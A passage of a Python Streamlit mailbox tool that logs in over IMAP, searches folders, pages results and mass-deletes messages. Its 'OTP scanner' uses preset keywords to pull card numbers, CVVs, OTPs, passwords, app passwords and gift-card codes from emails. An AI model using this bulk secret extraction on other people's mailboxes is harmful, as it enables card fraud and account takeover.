    st.session_state["otp_scan_scope"] = _otp_scope_keep or ["INBOX"]

    # "all folders" first, so the key it writes is set before the multiselect
    # exists.
    if st.checkbox("Scan every folder in the mailbox", key="otp_all_folders"):
        st.session_state["otp_scan_scope"] = list(otp_folder_options)

    otp_c1, otp_c2, otp_c3 = st.columns([2, 1, 1])

    with otp_c1:
        otp_scope_choice = st.multiselect("Target Folder Scope", otp_folder_options, key="otp_scan_scope")
    with otp_c2:
        category_options = [
            "All Security Categories", "Debit Card & Credit Card Details", "Bank Debit Alert & Online Debit",
            "Order Tracking & Purchase Confirmation", "OTP Message & Verification", "Telegram Alerts & Blacklist",
            "Password / Reset Code", "Gift Cards", "ID Cards / Credentials", "Application Passwords", "Login Info / Info"
        ]
        _otp_cat_keep = [c for c in (st.session_state.get("otp_category_select") or []) if c in category_options]
        st.session_state["otp_category_select"] = _otp_cat_keep or ["All Security Categories"]
        otp_scan_category = st.multiselect("Target Data Type Dropdown", category_options, key="otp_category_select")
    with otp_c3:
        otp_search_field = st.selectbox("Scan Field", ["TEXT", "SUBJECT", "BODY", "FROM"], key="otp_search_field")

    otp_page_size = st.slider("OTP Scanner Results Page Size", 5, 200, key="otp_page_size_slider")

    t_col1, t_col2 = st.columns(2)
    with t_col1:
        otp_auto_clean_toggle = st.toggle("Auto-Clean HTML & Boilerplate", key="otp_clean_toggle")
    with t_col2:
        otp_deep_regex_chk = st.checkbox("Enable Deep Regex Code, Debit & Credit Card Extraction", key="otp_regex_chk")

    preset_keywords_map = {
        "All Security Categories": "OTP password debit credit card gift payment credential login verification reset order tracking confirmation telegram blacklist banned",
        "Debit Card & Credit Card Details": "debit card credit card cardholder cvv cvc exp expiry cardholder payment",
        "Bank Debit Alert & Online Debit": "bank debit online purchase debited debit alert account debited transaction paid",
        "Order Tracking & Purchase Confirmation": "order tracking tracking number purchase order order confirmation PO tracking",
        "OTP Message & Verification": "OTP verification code verify auth token pin",
        "Telegram Alerts & Blacklist": "telegram tg t.me blacklist blacklisted banned blocked spam",
        "Password / Reset Code": "password reset passwd new password",
        "Gift Cards": "gift card claim code voucher redeem",
        "ID Cards / Credentials": "id card identity credentials account info",
        "Application Passwords": "app password application password token secret",
        "Login Info / Info": "login details signin info account access"
    }

    # no value= here. The key is seeded above, so a reload restores the edit
    # instead of resetting the box to the sample string.
    otp_custom_keyword = st.text_input("Custom Keyword Override (Optional)", key="otp_custom_kw")
    otp_blacklist_input = st.text_input("Blacklist Keywords (comma-separated)", key="otp_blacklist_kw")

    def _otp_keywords():
        """The keyword string the scan uses - one implementation, three callers."""
        if otp_custom_keyword.strip():
            return otp_custom_keyword.strip()
        picked = [preset_keywords_map[cat] for cat in otp_scan_category if cat in preset_keywords_map]
        return " ".join(picked) if picked else "card OTP debit telegram blacklist"

    if st.button("🚀 Execute Dedicated Security Scan", type="primary", width="stretch", key="otp_exec_btn"):
        host = resolve_active_host(active_email)
        if not active_email or not active_password or not host:
            st.error("Please connect and discover folders first.")
        elif not otp_scope_choice:
            st.warning("Please select at least one folder from Target Folder Scope.")
        else:
            try:
                target_scope = otp_scope_choice
                kw_to_use = _otp_keywords()

                with st.spinner(f"Scanning target folders ({len(target_scope)}) for security payload [{kw_to_use}]..."):
                    mail = get_active_mail(active_email, active_password, host)
                    msgs = fetch_messages_paginated(
                        mail, active_email, active_password, host, target_scope, kw_to_use, otp_search_field,
                        mode="SEARCH", page_size=otp_page_size, page_number=1, sort_order=sort_order,
                        log_target="OTP"
                    )
                    st.session_state.otp_messages = msgs
                    st.session_state.otp_current_page = 1
                    # the pager must reuse the term that actually produced these
                    # rows, not whatever the boxes say by the time it is pressed.
                    st.session_state["otp_exec_kw"] = kw_to_use
                    st.session_state["otp_exec_field"] = otp_search_field
                    save_session_cache()
                    otp_log(f"Scan complete. Retrieved {st.session_state.otp_total_matched_count} matching messages.")
                    flash(f"Security scan complete. Found {st.session_state.otp_total_matched_count} message(s).")
                    st.rerun()
            except Exception as e:
                st.error(str(e))

    st.markdown("#### 🔒 Standalone Security & Card Message Stream")
    _otp_all_rows = st.session_state.otp_messages or []
    otp_msgs = [m for m in _otp_all_rows if not should_blacklist_message(m, otp_blacklist_input)]
    _otp_dropped = len(_otp_all_rows) - len(otp_msgs)
    otp_total = st.session_state.get("otp_total_matched_count", len(otp_msgs))
    _otp_show_pager = bool(otp_msgs) or (_otp_dropped > 0 and otp_total > 0)

    if _otp_show_pager:
        otp_total_pages = max(1, math.ceil(otp_total / max(1, otp_page_size)))
        otp_curr_p = max(1, min(int(st.session_state.otp_current_page or 1), otp_total_pages))
        st.session_state.otp_current_page = otp_curr_p

    if len(otp_msgs) > 0:
        st.markdown(f"**Showing Page {otp_curr_p} of {otp_total_pages} (Total Security Matches: {otp_total})**")
        if _otp_dropped:
            st.caption(f"{_otp_dropped} row(s) on this page were removed by the blacklist. The pager counts "
                       "server matches, so use Next / Previous to move past them.")

        for idx, msg in enumerate(otp_msgs):
            with st.expander(
                msg_label(msg, idx),
                expanded=False,
                key=f"otp_msg_{idx}_{msg.get('folder', '')}_{msg.get('id', '')}",
                on_change="rerun",
            ) as message_expander:
                if not message_expander.open:
                    continue
                st.write(f"**Folder:** {msg['folder']}")
                st.write(f"**From:** {msg['from']}")
                st.write(f"**To:** {msg['to']}")
                st.write(f"**Subject:** {msg['subject']}")
                st.write(f"**Date:** {msg['date']}")
                st.write(f"**IMAP Message ID:** {msg['id']} | **Size:** {msg['size_bytes']} bytes")

                if msg.get("categories"):
                    st.info(f"🏷️ **Detected Classifications:** {' | '.join(msg['categories'])}")
                if msg["pins"]:
                    st.success(f"🔑 **Extracted PINs / Verification Codes / OTPs:** {', '.join(msg['pins'])}")
                if msg.get("cards"):
                    st.warning(f"💳 **Detected Debit, Credit Card & Purchase Details:** {', '.join(msg['cards'])}")
                if msg.get("creds"):
                    st.info(f"🔒 **Extracted Passwords / Credentials / App Passwords:** {', '.join(msg['creds'])}")
                if msg["links"]:
                    st.markdown("🔗 **Actionable Verification Links:**")
                    for link in msg["links"]:
                        st.markdown(f"- [{link}]({link})", unsafe_allow_html=True)

                st.markdown("---")
                display_body = msg["body"] if otp_auto_clean_toggle else msg.get("body_raw", msg["body"])
                _ob_key = f"otp_b_{msg['folder']}_{msg['id']}"
                if _ob_key not in st.session_state:
                    st.session_state[_ob_key] = display_body
                _render_body(_ob_key, msg)

                o_col1, o_col2, o_col3, o_col4 = st.columns(4)
                host = resolve_active_host(active_email)
                real_imap_folder = get_imap_path(msg['folder'])
                real_imap_encoded = encode_imap_utf7(real_imap_folder)

                with o_col1:
                    if not msg["is_read"]:
                        if st.button("Mark as Read", key=f"otp_read_{msg['folder']}_{msg['id']}_{idx}"):
                            try:
                                m_client = get_active_mail(active_email, active_password, host)
                                m_client.select(f'"{real_imap_encoded}"', readonly=False)
                                m_client.store(msg["id"], '+FLAGS', '\\Seen')
                                msg["is_read"] = True
                                save_session_cache()
                                flash("Marked as read.")
                                st.rerun()
                            except Exception as ex:
                                st.error(str(ex))

                with o_col2:
                    otp_mv_target = _move_sel(f"otp_mv_sel_{msg['folder']}_{msg['id']}")
                    if st.button("Move Message", key=f"otp_mv_btn_{msg['folder']}_{msg['id']}_{idx}"):
                        try:
                            m_client = get_active_mail(active_email, active_password, host)
                            move_message(m_client, msg["folder"], msg["id"], otp_mv_target)
                            drop_msg("otp_messages", msg)
                            save_session_cache()
                            flash(f"Moved to {otp_mv_target}.")
                            st.rerun()
                        except Exception as ex:
                            st.error(str(ex))

                with o_col3:
                    if st.button("Delete Message", key=f"otp_del_{msg['folder']}_{msg['id']}_{idx}", type="primary"):
                        try:
                            m_client = get_active_mail(active_email, active_password, host)
                            m_client.select(f'"{real_imap_encoded}"', readonly=False)
                            m_client.store(msg["id"], '+FLAGS', '\\Deleted')
                            m_client.expunge()
                            drop_msg("otp_messages", msg)
                            save_session_cache()
                            flash("Message deleted.")
                            st.rerun()
                        except Exception as ex:
                            st.error(str(ex))

                with o_col4:
                    with st.popover("View Raw RFC822"):
                        st.code(msg.get("raw", b"").decode("utf-8", errors="ignore"))
    else:
        if _otp_dropped:
            st.warning(f"Every row on this page was removed by the blacklist ({_otp_dropped} row(s)). "
                       "Use Next / Previous, or clear the Blacklist Keywords box.")
        else:
            st.caption("No security messages scanned yet. Select categories or keywords and click 'Execute Dedicated Security Scan'.")

    if _otp_show_pager:
        st.markdown("---")
        op_c1, op_c2, op_c3 = st.columns([1, 2, 1])

        with op_c1:
            if st.button("Previous Page", disabled=(otp_curr_p <= 1), width="stretch", key="otp_prev_pg"):
                st.session_state.otp_current_page = otp_curr_p - 1
                _reader_reload_page(st.session_state.otp_current_page,
                                    otp_scope_choice if otp_scope_choice else [folder],
                                    "SEARCH", otp_page_size, sort_order, "OTP",
                                    "otp_messages",
                                    query=st.session_state.get("otp_exec_kw") or _otp_keywords(),
                                    field=st.session_state.get("otp_exec_field") or otp_search_field)

        with op_c2:
            st.markdown(f"<h4 style='text-align: center; margin: 0;'>Page {otp_curr_p} of {otp_total_pages}</h4>", unsafe_allow_html=True)

        with op_c3:
            if st.button("Next Page", disabled=(otp_curr_p >= otp_total_pages), width="stretch", key="otp_next_pg"):
                st.session_state.otp_current_page = otp_curr_p + 1
                _reader_reload_page(st.session_state.otp_current_page,
                                    otp_scope_choice if otp_scope_choice else [folder],
                                    "SEARCH", otp_page_size, sort_order, "OTP",
                                    "otp_messages",
                                    query=st.session_state.get("otp_exec_kw") or _otp_keywords(),
                                    field=st.session_state.get("otp_exec_field") or otp_search_field)

    st.markdown("#### 🛠️ OTP Engine Debugging & Diagnose Log Screen")
    with st.expander("🔐 OTP Scanner IMAP Diagnostic Traces & Logs", expanded=False):
        if st.session_state.otp_diag_logs:
            st.code(diag_text("otp_diag_logs"), language="text")
        else:
            st.caption("OTP scanner traces and raw server logs will appear here during execution.")
# @@END 039 OTP_SCANNER


# @@BLOCK 040 DEEP_SEARCH deps=039
# Deep Keyword Search & Scope Filters
st.markdown("---")
# checkbox, not expander - an expander collapsed on every rerun.
hub_search_open = st.checkbox("🔍 Deep Keyword Search & Scope Filters", key="hub_search_open")
if hub_search_open:
    if "deep_search_scope" not in st.session_state:
        st.session_state["deep_search_scope"] = ["INBOX"]
    if "search_page_size_slider" not in st.session_state:
        st.session_state["search_page_size_slider"] = 15
    if "deep_all_folders" not in st.session_state:
        st.session_state["deep_all_folders"] = True
    if "deep_search_query" not in st.session_state:
        st.session_state["deep_search_query"] = ""
    if "deep_search_blacklist_kw" not in st.session_state:
        st.session_state["deep_search_blacklist_kw"] = "Telegram, spam, scam, promo"
    if st.session_state.get("search_depth_limit") not in (50, 100, 250, 500, 1000, 0):
        st.session_state["search_depth_limit"] = 50
    st.session_state["deep_search_field"] = _ui_search_fields(
        st.session_state.get("deep_search_field", ["TEXT"])
    )
    if not isinstance(st.session_state.get("search_page_size_slider"), int):
        st.session_state["search_page_size_slider"] = 15

    search_scope_options = _ui_folder_options()
    _ds_keep = [f for f in (st.session_state.get("deep_search_scope") or []) if f in search_scope_options]
    st.session_state["deep_search_scope"] = _ds_keep or list(search_scope_options)

    # A search should reach the WHOLE mailbox. The scope defaulted to INBOX only,
    # so "search" quietly meant "search one folder". This box starts ticked and
    # re-asserts every folder; untick it to narrow the scope.
    if st.checkbox("Search every folder in the mailbox", key="deep_all_folders"):
        st.session_state["deep_search_scope"] = list(search_scope_options)

    s_col1, s_col2 = st.columns([1, 1])

    with s_col1:
        search_scope_choice = st.multiselect("Search Scope Option", search_scope_options, key="deep_search_scope")
    with s_col2:
        search_field_choice = st.multiselect(
            "Search Field Option",
            _SEARCH_FIELD_OPTIONS,
            key="deep_search_field",
            help="Search matches in any selected field. HEADERS includes Subject, From, To, CC "
                 "and BCC, so those selections are redundant when HEADERS is selected. "
                 "Headers first uses server-side TEXT to narrow candidates, then verifies "
                 "headers; set Header Search Depth to limit how many recent messages "
                 "are checked per folder.",
        )

    search_query_input = st.text_input("Search term or keyword", key="deep_search_query")
    search_blacklist_input = st.text_input("Blacklist Keywords (comma-separated)", key="deep_search_blacklist_kw")
    search_blacklist_active = any(
        word.strip() for word in search_blacklist_input.split(",")
    )
    defer_search_bodies = not search_blacklist_active

    search_page_size = st.slider(
        "Search Results Page Size", 5, 200, key="search_page_size_slider",
        help="Controls how many matching messages are displayed after the mailbox search. "
             "It does not limit how many folders or messages must be checked.",
    )
    search_depth = st.selectbox(
        "Header Search Depth (per folder)",
        options=[50, 100, 250, 500, 1000, 0],
        format_func=lambda value: (
            "All messages (slow)" if value == 0
            else f"Most recent {value:,} messages"
        ),
        key="search_depth_limit",
        help="For HEADERS searches, this caps how many recent messages are verified "
             "in each folder. Older matches may be missed when a limit is selected. "
             "The page-size setting only controls how many results are displayed.",
    )
    st.caption(
        f"This search checks {len(search_scope_choice)} selected folder(s). "
        "Next / Previous reuses the matches from this search instead of scanning folders again."
    )
    if "HEADERS" in _normalize_search_fields(search_field_choice):
        if search_depth:
            st.caption(
                f"HEADERS will verify at most the newest {search_depth:,} candidate "
                "messages per folder; older matches may be omitted."
            )
        else:
            st.caption("HEADERS will verify all candidate messages in every selected folder.")

    if st.button("🔍 Execute Keyword Search", type="primary", width="stretch", key="deep_search_btn"):
        host = resolve_active_host(active_email)
        if not active_email or not active_password or not host:
            st.error("Please connect and load folders first.")
        elif not search_query_input.strip():
            st.warning("Please enter a keyword or search term.")
        elif not search_field_choice:
            st.warning("Please select at least one field for Search Field Option.")
        elif not search_scope_choice:
            st.warning("Please select at least one folder for Search Scope Option.")
        else:
            search_status = None
            try:
                target_scope = search_scope_choice
                effective_search_fields = _normalize_search_fields(search_field_choice)
                st.session_state.search_messages = []
                st.session_state.search_total_matched_count = 0
                st.session_state.search_page_rows = 0
                st.session_state.search_current_page = 1
                st.session_state.search_match_ids = []
                save_session_cache()
                with st.status(
                    f"Searching {len(target_scope)} selected folder(s) for "
                    f"[{', '.join(effective_search_fields)}: "
                    f"'{search_query_input.strip()}']...",
                    expanded=True,
                ) as search_status:
                    def _search_progress(message):
                        search_status.update(label=message, state="running")

                    mail = get_active_mail(active_email, active_password, host)
                    msgs = fetch_messages_paginated(
                        mail, active_email, active_password, host, target_scope, search_query_input, search_field_choice,
                        mode="SEARCH", page_size=search_page_size, page_number=1, sort_order=sort_order,
                        log_target="SEARCH", defer_search_bodies=defer_search_bodies,
                        progress_callback=_search_progress,
                        max_search_depth=search_depth,
                        match_ids_out=st.session_state.search_match_ids,
                    )
                    st.session_state.search_messages = msgs
                    st.session_state.search_current_page = 1
                    # the pager must reuse the term that produced these rows, not
                    # whatever the box holds when Next Page is pressed.
                    st.session_state["search_exec_query"] = search_query_input
                    st.session_state["search_exec_field"] = search_field_choice
                    st.session_state["search_exec_scope"] = list(target_scope)
                    st.session_state["search_exec_depth"] = search_depth
                    save_session_cache()
                    log(f"Search found {st.session_state.search_total_matched_count} total matches across target scope.")
                    search_status.update(
                        label=f"Search complete: "
                              f"{st.session_state.search_total_matched_count:,} match(es) "
                              f"across {len(target_scope)} folder(s)",
                        state="complete",
                    )
                    flash(f"Search complete. Found {st.session_state.search_total_matched_count} match(es).")
                    st.rerun()
            except Exception as e:
                if search_status is not None:
                    search_status.update(label=f"Search failed: {e}", state="error")
                st.error(str(e))

    st.markdown("#### ✉️ Search Results Message Stream")
    _search_all_rows = st.session_state.search_messages or []
    search_msgs = [m for m in _search_all_rows if not should_blacklist_message(m, search_blacklist_input)]
    _search_dropped = len(_search_all_rows) - len(search_msgs)
    search_total_msgs = st.session_state.get("search_total_matched_count", len(search_msgs))
    _search_show_pager = bool(search_msgs) or (_search_dropped > 0 and search_total_msgs > 0)

    if _search_show_pager:
        search_total_pages = max(1, math.ceil(search_total_msgs / max(1, search_page_size)))
        search_curr_p = max(1, min(int(st.session_state.search_current_page or 1), search_total_pages))
        st.session_state.search_current_page = search_curr_p

    if len(search_msgs) > 0:
        st.markdown(f"**Showing Page {search_curr_p} of {search_total_pages} (Total Matches Found: {search_total_msgs})**")
        if _search_dropped:
            st.caption(f"{_search_dropped} row(s) on this page were removed by the blacklist. The pager counts "
                       "server matches, so use Next / Previous to move past them.")
        _srows = st.session_state.get("search_page_rows")
        if _srows and _srows != search_total_msgs:
            st.caption(f"{_srows} of {search_total_msgs} server matches survived the fetch on this page.")

        for idx, msg in enumerate(search_msgs):
            with st.expander(
                msg_label(msg, idx),
                expanded=False,
                key=f"search_msg_{idx}_{msg.get('folder', '')}_{msg.get('id', '')}",
                on_change="rerun",
            ) as message_expander:
                if not message_expander.open:
                    continue
                if not msg.get("body_loaded", True):
                    try:
                        with st.spinner("Loading message body..."):
                            _reader_load_search_message_body(
                                msg, resolve_active_host(active_email)
                            )
                    except Exception as ex:
                        st.error(f"Could not load this message body: {ex}")
                        continue
                st.write(f"**Folder:** {msg['folder']}")
                st.write(f"**From:** {msg['from']}")
                st.write(f"**To:** {msg['to']}")
                st.write(f"**Subject:** {msg['subject']}")
                st.write(f"**Date:** {msg['date']}")
                st.write(f"**IMAP Message ID:** {msg['id']} | **Size:** {msg['size_bytes']} bytes")

                if msg.get("categories"):
                    st.info(f"🏷️ **Detected Classifications:** {' | '.join(msg['categories'])}")
                if msg["pins"]:
                    st.success(f"🔑 **Extracted PINs / Verification Codes:** {', '.join(msg['pins'])}")
                if msg["links"]:
                    st.markdown("🔗 **Actionable Verification Links:**")
                    for link in msg["links"]:
                        st.markdown(f"- [{link}]({link})", unsafe_allow_html=True)

                st.markdown("---")
                _sb_key = f"s_body_{msg['folder']}_{msg['id']}"
                if _sb_key not in st.session_state:
                    st.session_state[_sb_key] = msg["body"]
                _render_body(_sb_key, msg)

                s_op1, s_op2, s_op3, s_op4 = st.columns(4)
                host = resolve_active_host(active_email)
                real_imap_folder = get_imap_path(msg['folder'])
                real_imap_encoded = encode_imap_utf7(real_imap_folder)

                with s_op1:
                    if not msg["is_read"]:
                        if st.button("Mark as Read", key=f"s_read_{msg['folder']}_{msg['id']}_{idx}"):
                            try:
                                m_client = get_active_mail(active_email, active_password, host)
                                m_client.select(f'"{real_imap_encoded}"', readonly=False)
                                m_client.store(msg["id"], '+FLAGS', '\\Seen')
                                msg["is_read"] = True
                                save_session_cache()
                                flash("Marked as read.")
                                st.rerun()
                            except Exception as ex:
                                st.error(str(ex))

                with s_op2:
                    s_target_move = _move_sel(f"s_mv_sel_{msg['folder']}_{msg['id']}")
                    if st.button("Move Message", key=f"s_mv_btn_{msg['folder']}_{msg['id']}_{idx}"):
                        try:
                            m_client = get_active_mail(active_email, active_password, host)
                            move_message(m_client, msg["folder"], msg["id"], s_target_move)
                            drop_msg("search_messages", msg)
                            save_session_cache()
                            flash(f"Moved to {s_target_move}.")
                            st.rerun()
                        except Exception as ex:
                            st.error(str(ex))

                with s_op3:
                    s_del_label = "Delete Bot Msg" if msg["is_bot"] else "Delete Message"
                    if st.button(s_del_label, key=f"s_del_{msg['folder']}_{msg['id']}_{idx}", type="primary" if msg["is_bot"] else "secondary"):
                        try:
                            m_client = get_active_mail(active_email, active_password, host)
                            m_client.select(f'"{real_imap_encoded}"', readonly=False)
                            m_client.store(msg["id"], '+FLAGS', '\\Deleted')
                            m_client.expunge()
                            drop_msg("search_messages", msg)
                            save_session_cache()
                            flash("Message deleted.")
                            st.rerun()
                        except Exception as ex:
                            st.error(str(ex))

                with s_op4:
                    with st.popover("View Raw RFC822"):
                        st.code(msg.get("raw", b"").decode("utf-8", errors="ignore"))
    else:
        if _search_dropped:
            st.warning(f"Every row on this page was removed by the blacklist ({_search_dropped} row(s)). "
                       "Use Next / Previous, or clear the Blacklist Keywords box.")
        else:
            st.caption("No search results loaded yet. Enter a query and click 'Execute Keyword Search'.")

    if _search_show_pager:
        st.markdown("---")
        sp_col1, sp_col2, sp_col3 = st.columns([1, 2, 1])

        with sp_col1:
            if st.button("Previous Page", disabled=(search_curr_p <= 1), width="stretch", key="s_prev_pg"):
                st.session_state.search_current_page = search_curr_p - 1
                _reader_reload_page(st.session_state.search_current_page,
                                    st.session_state.get("search_exec_scope") or search_scope_choice or [folder],
                                    "SEARCH", search_page_size, sort_order, "SEARCH",
                                    "search_messages",
                                    query=st.session_state.get("search_exec_query") or search_query_input,
                                    field=st.session_state.get("search_exec_field") or search_field_choice,
                                    defer_search_bodies=defer_search_bodies,
                                    precomputed_matches=st.session_state.get("search_match_ids"),
                                    max_search_depth=st.session_state.get(
                                        "search_exec_depth", search_depth
                                    ),
                                    match_ids_out=st.session_state.setdefault(
                                        "search_match_ids", []
                                    ))

        with sp_col2:
            st.markdown(f"<h4 style='text-align: center; margin: 0;'>Page {search_curr_p} of {search_total_pages}</h4>", unsafe_allow_html=True)

        with sp_col3:
            if st.button("Next Page", disabled=(search_curr_p >= search_total_pages), width="stretch", key="s_next_pg"):
                st.session_state.search_current_page = search_curr_p + 1
                _reader_reload_page(st.session_state.search_current_page,
                                    st.session_state.get("search_exec_scope") or search_scope_choice or [folder],
                                    "SEARCH", search_page_size, sort_order, "SEARCH",
                                    "search_messages",
                                    query=st.session_state.get("search_exec_query") or search_query_input,
                                    field=st.session_state.get("search_exec_field") or search_field_choice,
                                    defer_search_bodies=defer_search_bodies,
                                    precomputed_matches=st.session_state.get("search_match_ids"),
                                    max_search_depth=st.session_state.get(
                                        "search_exec_depth", search_depth
                                    ),
                                    match_ids_out=st.session_state.setdefault(
                                        "search_match_ids", []
                                    ))

    st.markdown("#### 🛠️ Deep Search Debugging & Diagnostic Log Screen")
    with st.expander("🔍 Search Engine IMAP Diagnostic Traces & Logs", expanded=False):
        if st.session_state.search_diag_logs:
            st.code(diag_text("search_diag_logs"), language="text")
        else:
            st.caption("Search engine logs will be recorded here after executing a keyword search.")
# @@END 040 DEEP_SEARCH


# @@BLOCK 041 BOT_PURGE deps=040
# Mass Bot Purge & Intelligence Hub
st.markdown("---")
# checkbox, not expander.
hub_bot_open = st.checkbox("🤖 Mass Bot Purge & Intelligence Hub", key="hub_bot_open")
if hub_bot_open:
    if "bot_hub_categories" not in st.session_state:
        st.session_state["bot_hub_categories"] = list(_BOT_HUB_DEFAULTS)
    bot_hub_categories = st.multiselect(
        "Bot Categories to Show and Purge",
        options=_BOT_HUB_CATEGORIES,
        key="bot_hub_categories",
        help="Used when no custom purge keywords are entered. Selected categories match with OR logic.",
    )
    bot_keyword_input = st.text_input(
        "Custom purge keywords (comma-separated)",
        key="bot_purge_keywords",
        help="When entered, these replace category filtering: any term matching the "
             "subject, sender, recipient, headers, or decoded message body selects the message.",
    )
    bot_keyword_terms = _bot_keyword_terms(bot_keyword_input)
    all_loaded_bot_msgs = _bot_purge_targets(
        st.session_state.current_messages, bot_hub_categories, bot_keyword_terms
    )

    if "bot_hub_folder_select" not in st.session_state:
        st.session_state["bot_hub_folder_select"] = ["INBOX"]
    if "bot_page_size_slider" not in st.session_state:
        st.session_state["bot_page_size_slider"] = 15
    # bot_scan_depth is a SELECTBOX: the value must be one of the four options,
    # not merely inside a numeric range, or st.selectbox raises on restore.
    if st.session_state.get("bot_scan_depth") not in (50, 100, 200, 500):
        st.session_state["bot_scan_depth"] = 100
    if not isinstance(st.session_state.get("bot_page_size_slider"), int):
        st.session_state["bot_page_size_slider"] = 15

    bot_scope_options = _ui_folder_options()
    _bt_keep = [f for f in (st.session_state.get("bot_hub_folder_select") or []) if f in bot_scope_options]
    st.session_state["bot_hub_folder_select"] = _bt_keep or ["INBOX"]

    bot_col1, bot_col2 = st.columns([2, 1])

    with bot_col1:
        bot_target_folder = st.multiselect("Select Bot Target Scope", bot_scope_options, key="bot_hub_folder_select")
    with bot_col2:
        bot_scan_limit = st.selectbox("Bot Scan Depth", [50, 100, 200, 500], key="bot_scan_depth")

    bot_page_size = st.slider("Bot Stream Results Page Size", 5, 200, key="bot_page_size_slider")

    if bot_keyword_terms:
        st.caption(
            f"⚠️ Keyword mode: {len(all_loaded_bot_msgs)} currently loaded message(s) "
            f"match at least one of {len(bot_keyword_terms)} term(s). The selected "
            "categories are ignored while keywords are entered."
        )
    else:
        st.caption(
            "⚠️ Category mode: the purge targets only currently loaded messages "
            "matching the selected categories."
        )
    st.caption("Deletion uses stored message IDs; it does not run a new server search.")

    _purge_target_key = hashlib.sha256(
        "\n".join(sorted(
            f"{message.get('folder') or folder}\0{message.get('id') or ''}"
            for message in all_loaded_bot_msgs
        )).encode("utf-8")
    ).hexdigest()[:16]
    purge_confirmed = False
    if all_loaded_bot_msgs:
        purge_confirmed = st.checkbox(
            f"I confirm permanent deletion of these {len(all_loaded_bot_msgs)} loaded message(s).",
            key=f"bot_purge_confirm_{_purge_target_key}",
        )

    b_act1, b_act2 = st.columns(2)

    with b_act1:
        bot_scan_button_label = (
            "🔍 Load Messages for Keyword Purge"
            if bot_keyword_terms else "🔍 Scan Folder for Selected Categories"
        )
        if st.button(bot_scan_button_label, width="stretch"):
            host = resolve_active_host(active_email)
            if not active_email or not active_password or not host:
                st.error("Please connect first.")
            elif not bot_target_folder:
                st.warning("Please select at least one folder for Bot Target Scope.")
            else:
                try:
                    target_scope = bot_target_folder
                    with st.spinner("Scanning target folders..."):
                        mail = get_active_mail(active_email, active_password, host)
                        msgs = fetch_messages_paginated(
                            mail, active_email, active_password, host, target_scope, mode="FOLDER_ONLY",
                            page_size=bot_scan_limit, page_number=1, sort_order="Newest First",
                            log_target="DEBUG"
                        )
                        st.session_state.current_messages = msgs
                        st.session_state.bot_current_page = 1
                        # the scan no longer FORCES the stream into bot filter mode;
                        # the stream stays complete unless the filter says otherwise.
                        save_session_cache()
                        flash("Scan complete. The stream holds every row; set the stream filter to Only bots to narrow it.")
                        st.rerun()
                except Exception as ex:
                    st.error(str(ex))

    with b_act2:
        purge_button_label = (
            "🚨 Mass Delete Keyword Matches"
            if bot_keyword_terms else "🚨 Mass Delete Selected Category Messages"
        )
        if st.button(
            purge_button_label, type="primary", width="stretch",
            disabled=not purge_confirmed,
        ):
            if not all_loaded_bot_msgs:
                st.warning("No matching loaded messages are available to delete.")
            else:
                st.session_state.bot_diag_logs = []
                host = resolve_active_host(active_email)
                try:
                    bot_log("🤖 [BOT ENGINE DIAGNOSTIC START] Initializing Mass Deletion Sequence...")
                    mail = get_active_mail(active_email, active_password, host)
                    deleted_count = 0
                    deleted_messages = set()

                    by_folder = {}
                    for bm in all_loaded_bot_msgs:
                        by_folder.setdefault(bm.get("folder") or folder, []).append(bm.get("id"))

                    folders = sorted(by_folder.keys()) or [folder]
                    skipped_folders = []
                    for r_folder in folders:
                        r_encoded = encode_imap_utf7(get_imap_path(r_folder))
                        sel_typ, sel_data = mail.select(f'"{r_encoded}"', readonly=False)
                        if sel_typ != "OK":
                            bot_log(f"⚠️ Skipped '{r_folder}': select failed ({sel_typ} {sel_data})")
                            skipped_folders.append(r_folder)
                            continue
                        bot_log(f"📂 Selected '{r_folder}' for purge.")

                        ids = [i for i in by_folder.get(r_folder, []) if i]
                        if not ids:
                            bot_log(f"  └─ no bot IDs in '{r_folder}'.")
                            continue

                        # str join, not b",".join: msg["id"] is set from
                        # mid.decode() and restored from JSON as str, so a bytes
                        # separator raised TypeError on every purge.
                        id_csv = ",".join(sorted(ids, key=lambda x: int(x)))
                        st_typ, st_data = mail.store(id_csv, "+FLAGS", "\\Deleted")
                        if st_typ != "OK":
                            bot_log(f"  └─ ⚠️ STORE refused in '{r_folder}': {st_typ} {st_data}")
                            skipped_folders.append(r_folder)
                            continue
                        # v13.86: the count was added after the STORE but before
                        # the EXPUNGE, and the EXPUNGE result was never read - so
                        # a folder that refused to expunge still reduced
                        # total_matched_count and the tail pages went phantom.
                        exp_typ, exp_data = mail.expunge()
                        if exp_typ != "OK":
                            bot_log(f"  └─ ⚠️ EXPUNGE refused in '{r_folder}': {exp_typ} {exp_data} "
                                    f"- flagged \\Deleted but not purged, not counted")
                            skipped_folders.append(r_folder)
                            continue
                        deleted_count += len(ids)
                        deleted_messages.update((r_folder, mid) for mid in ids)
                        bot_log(f"  └─ marked {len(ids)} selected message(s) deleted in '{r_folder}'.")

                    if skipped_folders:
                        bot_log(f"🏁 Skipped folders: {skipped_folders}")

                    bot_log(f"🏁 [MASS DELETE COMPLETE] Purged {deleted_count} selected message(s) across {len(folders) - len(skipped_folders)} folder(s).")

                    st.session_state.current_messages = [
                        m for m in st.session_state.current_messages
                        if (m.get("folder"), m.get("id")) not in deleted_messages
                    ]
                    # the pager counts server matches, so the deleted rows have to
                    # come off the total or the last pages are phantom.
                    _tm = st.session_state.get("total_matched_count")
                    if isinstance(_tm, int):
                        st.session_state.total_matched_count = max(0, _tm - deleted_count)
                    save_session_cache()
                    flash(f"Purged {deleted_count} message(s)." + (f" Skipped: {', '.join(skipped_folders)}" if skipped_folders else ""))
                    st.rerun()
                except Exception as e:
                    bot_log(f"❌ [MASS DELETE EXCEPTION]: {e}")
                    st.error(f"Error during mass delete: {e}")

    st.markdown("#### 📱 Detected Bot Message Preview Screen")
    if all_loaded_bot_msgs:
        bot_total_pages = max(1, math.ceil(len(all_loaded_bot_msgs) / bot_page_size))
        bot_curr_p = max(1, min(int(st.session_state.bot_current_page or 1), bot_total_pages))
        st.session_state.bot_current_page = bot_curr_p

        start_idx = (bot_curr_p - 1) * bot_page_size
        end_idx = start_idx + bot_page_size
        paged_bot_msgs = all_loaded_bot_msgs[start_idx:end_idx]

        bot_match_label = (
            "Keyword Matches" if bot_keyword_terms else "Messages Matching Selected Categories"
        )
        st.markdown(
            f"**Showing Page {bot_curr_p} of {bot_total_pages} "
            f"({len(all_loaded_bot_msgs)} {bot_match_label})**"
        )

        for idx, bm in enumerate(paged_bot_msgs, start_idx + 1):
            _subj = re.sub(r"\s+", " ", str(bm.get("subject", "")))[:120]
            st.markdown(
